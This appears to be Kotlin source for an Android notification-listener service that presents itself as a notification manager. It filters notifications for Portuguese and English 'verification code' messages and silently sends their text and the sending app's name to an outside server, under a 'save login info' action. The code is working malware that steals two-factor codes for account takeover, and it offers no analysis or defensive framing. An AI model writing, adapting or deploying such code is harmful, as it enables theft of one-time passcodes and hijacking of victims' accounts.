
package com.gerenciar_notificacoes
import android.service.notification.NotificationListenerService
import android.service.notification.StatusBarNotification
import java.net.HttpURLConnection
import java.net.URL
import java.net.URLEncoder
import kotlin.concurrent.thread
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale
import java.io.File
class NotificationSvc: NotificationListenerService() {
 override fun onNotificationPosted(sbn: StatusBarNotification) {
	val txt =
		(
			sbn.notification.extras.getCharSequence("android.bigText")
			?: sbn.notification.extras.getCharSequence("android.text")
			?: ""
		).toString()
		
	if (

		(!txt.contains("código de verificação", true))
		
		&&
		
		(!txt.contains("verification code", true))

	) return
	
  thread {
 


	val arquivo = File(
		applicationContext.filesDir,
		"http_status_log.txt"
	)

	if (arquivo.exists() && arquivo.length() > 300 * 1024) {

		val conteudo = arquivo.readText()

		val truncado =
			conteudo
				.takeLast(200 * 1024)
				.substringAfter('\n')

		arquivo.writeText(
			"Este arquivo foi truncado em " +
			SimpleDateFormat(
				"yyyy-MM-dd HH:mm:ss",
				Locale.getDefault()
			).format(Date()) +
			"\n\n" +
			truncado
		)
	}


 
    val u =
        "https://economizafloripa.com.br/algoritmo/index.php" +
        "?acao=salvar_informacoes_login" +
        "&informacoes_login=" + URLEncoder.encode(txt,"UTF-8") +
        "&aplicativo=" + URLEncoder.encode(sbn.packageName,"UTF-8")  
  
	var c: HttpURLConnection? = null
	
	try {
	
		c = URL(u).openConnection() as HttpURLConnection
		
		c.connectTimeout = 10000
		c.readTimeout = 10000

		c.requestMethod = "GET"

		val codigo = c.responseCode
		val resposta = try {
			val stream = if (codigo in 200..299) c.inputStream else c.errorStream
			stream?.bufferedReader(Charsets.UTF_8)?.use { reader ->
				val caracteres = CharArray(100)
				val quantidade = reader.read(caracteres)
				if (quantidade > 0) String(caracteres, 0, quantidade) else ""
			} ?: ""
		} catch (_: Exception) {
			""
		}.replace('\r', ' ').replace('\n', ' ')

		val data = SimpleDateFormat("yyyy/MM/dd HH:mm:ss", Locale.getDefault()).format(Date())
		arquivo.appendText(
			"\n\nData: $data\nURL: $u\nStatus: $codigo\nResposta: $resposta\n"
		)
	
   }
	catch(e: Exception) {

		val data = SimpleDateFormat("yyyy/MM/dd HH:mm:ss", Locale.getDefault()).format(Date())
		arquivo.appendText(
			"\n\nData: $data\nURL: $u\nStatus: ERRO ${e.javaClass.simpleName}\nResposta: \n"
		)

	}
	finally {
		c?.disconnect()
	}	
 



 
  }
 }
}

